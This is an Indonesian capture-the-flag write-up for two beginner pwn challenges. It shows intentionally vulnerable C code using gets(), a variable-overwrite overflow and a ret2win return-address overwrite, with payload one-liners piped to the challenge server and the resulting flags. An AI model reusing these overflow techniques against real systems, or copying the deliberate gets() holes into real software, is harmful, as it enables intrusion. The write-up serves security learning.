# Are You Admin?
## Desc
Program menanyakan nama. Hanya "admin" yang boleh melihat flag. Buffer nama-nya... agak kekecilan.

Server: nc 15.232.89.109 9001

Format flag: GEMASTIK19{...}

## Chall
```c
#include <stdio.h>
#include <string.h>

// Baby pwn: overflow `name` untuk mengubah `admin` menjadi bukan nol.
int main() {
    volatile int admin = 0;
    char name[16];

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("Siapa nama kamu? ");
    gets(name);   // sengaja rawan overflow

    if (admin != 0) {
        printf("Halo admin! Ini flagnya:\n");
        FILE *f = fopen("flag.txt", "r");
        char buf[128];
        if (f) { fgets(buf, sizeof(buf), f); printf("%s\n", buf); fclose(f); }
        else printf("(flag.txt tidak ditemukan)\n");
    } else {
        printf("Halo %s, kamu bukan admin.\n", name);
    }
    return 0;
}
```

## Solution
dari sini kita tahu bahwa offset untuk variabel admin adalah 16 byte (16 byte untuk name). maka 16byte + byte untuk admin (5 byte) = 21 byte.

```bash
python3 << EOF
print('A'*21)
EOF
# AAAAAAAAAAAAAAAAAAAAA

nc 15.232.89.109 9001
# AAAAAAAAAAAAAAAAAAAAA

python3 -c 'import sys; sys.stdout.buffer.write(b"A"*21 + b"\n")' | nc 15.232.89.109 9001
# GEMASTIK19{0v3rfl0w_ubah_var}
```

## Flag
GEMASTIK19{0v3rfl0w_ubah_var}

---

# Call Me
## Desc
Ada fungsi win() yang tidak pernah dipanggil. Buat program melompat ke sana.

Server: nc 15.232.89.109 9002

Format flag: GEMASTIK19{...}

## Chall
```c
#include <stdio.h>
#include <string.h>

// Baby ret2win: overflow return address ke fungsi win().
void win() {
    printf("Kamu menang! Flag:\n");
    FILE *f = fopen("flag.txt", "r");
    char buf[128];
    if (f) { fgets(buf, sizeof(buf), f); printf("%s\n", buf); fclose(f); }
    else printf("(flag.txt tidak ditemukan)\n");
}

void vuln() {
    char buf[32];
    printf("Masukkan sesuatu: ");
    gets(buf);   // rawan overflow
}

int main() {
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("Bisakah kamu memanggil win()?\n");
    vuln();
    printf("Selesai secara normal.\n");
    return 0;
}

```

## Solution
dari sini kita tahu bahwa offset untuk return address adalah 40 byte (32 byte untuk buf + 8 byte untuk saved rbp). kita bisa menggunakan gdb untuk mendapatkan alamat dari fungsi win().

```bash
gcc chall.c -o chall -fno-stack-protector -no-pie
gdb chall
info addr win
# 0x4011f6
```

```bash
python3 << EOF
from pwn import *
print(p64(0x4011f6))
EOF
# b'\xf6\x11@\x00\x00\x00\x00\x00'

python3 -c 'import sys; sys.stdout.buffer.write(b"A"*40 + b"\xf6\x11\x40\x00\x00\x00\x00\x00" + b"\n")' |  nc 15.232.89.109 9002
# Bisakah kamu memanggil win()?
# Masukkan sesuatu: Kamu menang! Flag:
# GEMASTIK19{r3t2w1n_l0mpat_k3_win}
```

## Flag
GEMASTIK19{r3t2w1n_l0mpat_k3_win}
